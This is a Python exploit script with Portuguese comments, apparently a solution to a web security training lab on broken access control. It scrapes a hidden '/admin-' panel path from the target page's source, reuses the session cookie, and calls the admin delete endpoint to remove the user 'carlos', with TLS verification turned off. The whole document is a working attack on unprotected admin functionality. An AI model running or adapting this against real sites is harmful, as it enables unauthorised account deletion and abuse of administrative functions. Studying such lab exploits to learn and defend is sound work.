import requests, sys, urllib3, re
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def delete_user(url):
    r = requests.get(url, verify=False)

    #Cookies
    session_cookies = r.cookies.get_dict().get('session')

    #caminho do painel administrativo
    soup = BeautifulSoup(r.text, 'lxml')
    admin_instance = soup.find(text=re.compile("/admin-"))
    admin_path = re.search("href, '(.*)'", admin_instance).group(1)
    print(admin_path)

    #deletando
    cookies = {'session': session_cookies}
    delete_url_carlos = url+admin_path+"delete?username=carlos"
    r = requests.get(delete_url_carlos, cookies=cookies, verify=False)
    if r.status_code == 200:
        print("[+] Deletando carlos...")
    else:
        print("[-]Falha ao deletar")

def main():
    if len(sys.argv) != 2:
        print("Metodo de uso")
        sys.exit(-1)

    url = sys.argv[1]
    print('[!] Deletando...')
    delete_user(url)

if __name__ == "__main__":
    main()